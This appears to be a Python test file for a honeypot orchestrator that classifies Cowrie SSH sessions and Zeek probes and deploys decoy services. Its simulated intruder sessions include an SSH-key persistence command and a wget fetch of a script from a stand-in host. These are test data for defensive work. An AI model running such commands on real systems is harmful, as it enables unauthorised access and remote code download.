#!/usr/bin/env python3
import json
import os
import queue
import sys
import tempfile
import threading

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from orchestrator import Orchestrator, load_runtime
from state_db import StateDB

HOST, KALI = "192.168.71.128", "192.168.71.129"


class StubClassifier:
    def __init__(self, k=3, verdict="Bot"):
        self.k, self.verdict, self.calls = k, verdict, 0

    def classify(self, cmds, login_ts=None, tty_records=None):
        self.calls += 1
        n = len([c for c in cmds if (c[1] or "").strip()])
        if n < self.k:
            return {"verdict": "Uncertain", "p_human": None, "model": None, "n_lines": n,
                    "reason": f"pending: {n}/{self.k} input lines"}
        return {"verdict": self.verdict, "p_human": 0.0 if self.verdict == "Bot" else 1.0,
                "model": "STUB", "n_lines": n, "reason": f"STUB at line {self.k}"}


class StubExecutor:
    def __init__(self):
        self.requests, self.login_jobs, self.assigned = [], [], {}

    def counts(self, ip, svc):
        mine = [s for (i, s) in self.assigned.values() if i == ip]
        return len(mine), svc in mine, len(self.assigned)

    def request_deploy(self, ip, svc, profile, logins=None, trigger=None):
        self.requests.append((ip, svc, profile, logins, trigger))
        self.assigned[f"{svc}-{len(self.assigned)}"] = (ip, svc)

    def ssh_decoy_of(self, ip):
        return next((d for d, (i, s) in self.assigned.items() if i == ip and s == "ssh"), None)

    def add_logins(self, did, logins):
        self.login_jobs.append((did, logins))


def setup(verdict="Bot", mode="deploy", real=(), shared=False):
    db = StateDB(os.path.join(tempfile.mkdtemp(prefix="acdf_orch_"), "t.db"))
    clf, ex = StubClassifier(verdict=verdict), StubExecutor()
    rt = load_runtime(None)
    rt["mode"], rt["host_ip"] = mode, HOST
    if not shared:
        rt["shared"] = {}
    return Orchestrator(clf, db, rt, ex, real, out=lambda *_: None), clf, db, ex


def ev(eid, sid="s1", **kw):
    return {"eventid": eid, "session": sid, "src_ip": KALI, **kw}


def feed(o, events):
    for t, e in events:
        o.handle(("COWRIE_EVENT", t, e))


def session(sid="s1", cmds=("whoami", "uname -a", "ls", "exit"), user="root", pw="123456"):
    out = [(100.0, ev("cowrie.session.connect", sid)),
           (101.0, ev("cowrie.login.success", sid, username=user, password=pw))]
    out += [(102.0 + i, ev("cowrie.command.input", sid, input=c)) for i, c in enumerate(cmds)]
    out.append((110.0, ev("cowrie.session.closed", sid)))
    return out


def decisions(db):
    return [(r[0], r[1], json.loads(r[2])) for r in
            db.db.execute("SELECT event_type, action, reason_json FROM decisions ORDER BY id")]


def conn(port=3306, state="REJ", ts=200.0):
    return ("ZEEK_CONN", ts, {"ts": ts, "uid": "C1", "id.orig_h": KALI, "id.orig_p": 40000,
                              "id.resp_h": HOST, "id.resp_p": port, "proto": "tcp",
                              "conn_state": state})


def test_decision_exactly_at_line_k_and_bot_stays():
    o, clf, db, ex = setup("Bot")
    feed(o, session()[:4])
    assert decisions(db) == []
    feed(o, session()[4:5])
    (etype, action, r), = decisions(db)
    assert (etype, action, r["verdict"]) == ("COWRIE_EVENT", "KEEP_IN_COWRIE", "Bot")
    assert ex.requests == []


def test_human_gets_ssh_decoy_with_cowrie_account():
    o, clf, db, ex = setup("Human")
    feed(o, session())
    (etype, action, r), = decisions(db)
    assert action == "DEPLOY" and r["policy"]["svc"] == "ssh" and r["profile"] == "rich"
    (ip, svc, profile, logins, trig), = ex.requests
    assert (ip, svc) == (KALI, "ssh") and logins == [{"user": "root", "password": "123456", "keys": [], "files": [],
                                                      "history": ["whoami", "uname -a", "ls"]}]
    assert trig["ts"] == 104.0 and trig["id"] >= 1
    assert "123456" not in json.dumps(decisions(db))
    assert clf.calls == 3 and o.ctx == {}


def test_second_human_session_reuses_and_new_account_is_added():
    o, clf, db, ex = setup("Human")
    feed(o, session("A"))
    feed(o, session("B", user="admin", pw="pw2"))
    assert [d[1] for d in decisions(db)] == ["DEPLOY", "REUSE"]
    assert len(ex.requests) == 1
    assert [(d, [x["user"] for x in ls]) for d, ls in ex.login_jobs] == [
        ("ssh-0", ["root"]), ("ssh-0", ["admin"]), ("ssh-0", ["root", "admin"])]
    assert ex.login_jobs[0][1][0]["history"] == ["whoami", "uname -a", "ls", "exit"]


def test_handover_state_keys_and_downloads():
    o, clf, db, ex = setup("Human")
    key = "ssh-ed25519 " + "B" * 68 + " op"
    ev_s = session(cmds=("cd /tmp", f'echo "{key}" >> ~/.ssh/authorized_keys', "wget http://h/x.sh", "ls"))
    feed(o, ev_s[:5])
    o.handle(("COWRIE_EVENT", 105.5, ev("cowrie.session.file_download", url="http://h/x.sh", outfile=__file__)))
    feed(o, ev_s[5:])
    (ip, svc, profile, logins, trig), = ex.requests
    assert logins[0]["keys"] == [key] and logins[0]["files"] == []
    (did, synced), = ex.login_jobs
    assert synced[0]["files"] == [{"path": "/tmp/x.sh", "src": __file__}] and synced[0]["history"][-1] == "ls"
    assert key not in json.dumps(decisions(db))


def test_log_only_mode_decides_but_starts_nothing():
    o, clf, db, ex = setup("Human", mode="log_only")
    feed(o, session())
    o.handle(conn())
    assert [d[1] for d in decisions(db)] == ["DEPLOY", "DEPLOY"] and ex.requests == []
    assert all(d[2]["mode"] == "log_only" for d in decisions(db))


def test_probe_paths_are_all_recorded():
    o, clf, db, ex = setup(real={8080})
    o.handle(conn(3306, ts=200.0))
    o.handle(conn(3306, ts=201.0))
    o.handle(conn(8080, ts=202.0))
    o.handle(conn(5432, ts=203.0))
    o.handle(conn(22, ts=204.0))
    o.handle(conn(3306, ts=300.0))
    acts = [(d[0], d[1], d[2]["probe"]["port"]) for d in decisions(db)]
    assert acts == [("PROBE", "DEPLOY", 3306), ("PROBE", "IGNORE", 8080),
                    ("PROBE", "LOG_PROBE", 5432), ("PROBE", "REUSE", 3306)]
    assert [(r[1], r[4]["ts"]) for r in ex.requests] == [("sql", 200.0)]
    assert o.stats["probes"] == 4 and o.stats["zeek_conns"] == 6


def fast(port=3306, stage="syn", ts=200.0, src=KALI):
    return ("ZEEK_FAST", ts, {"ts": ts, "uid": "F1", "id.orig_h": src, "id.orig_p": 50000,
                              "id.resp_h": HOST, "id.resp_p": port, "stage": stage})


def test_shared_ports_syn_recorded_handshake_deploys():
    o, clf, db, ex = setup(shared=True)
    assert o.shared_ports == {3306, 8080}
    o.handle(fast(3306, "syn", 200.0))
    o.handle(fast(3306, "syn", 200.5))
    o.handle(fast(3306, "established", 200.01))
    o.handle(fast(3306, "established", 230.0))
    o.handle(fast(3306, "established", 300.0))
    o.handle(fast(5432, "syn", 201.0))
    o.handle(fast(8080, "syn", 202.0, src="172.30.0.9"))
    acts = [(d[0], d[1], d[2]["probe"]["port"], d[2]["probe"]["stage"]) for d in decisions(db)]
    assert acts == [("PROBE_FAST", "SHARED_ANSWER", 3306, "syn"), ("PROBE_FAST", "DEPLOY", 3306, "established"),
                    ("PROBE_FAST", "REUSE", 3306, "established")], acts
    assert [(r[0], r[1], r[4]["ts"]) for r in ex.requests] == [(KALI, "sql", 200.01)]
    assert o.stats["zeek_fast"] == 7 and o.stats["probes"] == 3


def test_shared_port_refused_is_an_alarm_not_a_deploy():
    o, clf, db, ex = setup(shared=True)
    o.handle(conn(3306, ts=200.0))
    o.handle(conn(5432, ts=201.0))
    assert [d[1] for d in decisions(db)] == ["SHARED_DOWN", "LOG_PROBE"] and ex.requests == []


def test_shared_never_shadows_a_real_service_and_defaults_agree():
    o, clf, db, ex = setup(shared=True, real={8080})
    assert o.shared_ports == {3306}
    o.handle(fast(8080, "established"))
    assert decisions(db) == [] and ex.requests == []
    import decoy_manager
    assert load_runtime(None)["shared"] == decoy_manager.DEFAULT_SHARED


def test_every_path_writes_a_decision_row():
    o, clf, db, ex = setup("Bot")
    feed(o, session("bot"))
    o.clf.verdict = "Human"
    feed(o, session("hum"))
    o.handle(conn(3306))
    o.handle(conn(6379))
    kinds = {(d[0], d[1]) for d in decisions(db)}
    assert kinds == {("COWRIE_EVENT", "KEEP_IN_COWRIE"), ("COWRIE_EVENT", "DEPLOY"),
                     ("PROBE", "DEPLOY"), ("PROBE", "LOG_PROBE")}


def test_short_session_has_no_verdict():
    o, clf, db, ex = setup()
    feed(o, session(cmds=("ls", "")))
    assert decisions(db) == []
    s = dict(db.db.execute("SELECT * FROM sessions WHERE session_id='s1'").fetchone())
    assert s["verdict"] is None and s["n_lines"] == 1


def test_two_interleaved_sessions_and_bad_event():
    o, clf, db, ex = setup()
    a, b = session("A"), session("B")
    q, stop = queue.Queue(), threading.Event()
    q.put(("COWRIE_EVENT", 1.0, {"eventid": "cowrie.command.input"}))
    for t, e in sorted(a + b, key=lambda x: x[0]):
        q.put(("COWRIE_EVENT", t, e))
    threading.Timer(1.0, stop.set).start()
    o.run(q, stop)
    assert {r[0] for r in db.db.execute("SELECT session_id FROM decisions")} == {"A", "B"}
    assert o.ctx == {}


if __name__ == "__main__":
    tests = [v for k, v in sorted(globals().items()) if k.startswith("test_")]
    for t in tests:
        t()
        print(f"  PASS {t.__name__}")
    print(f"[+] {len(tests)} tests passed")
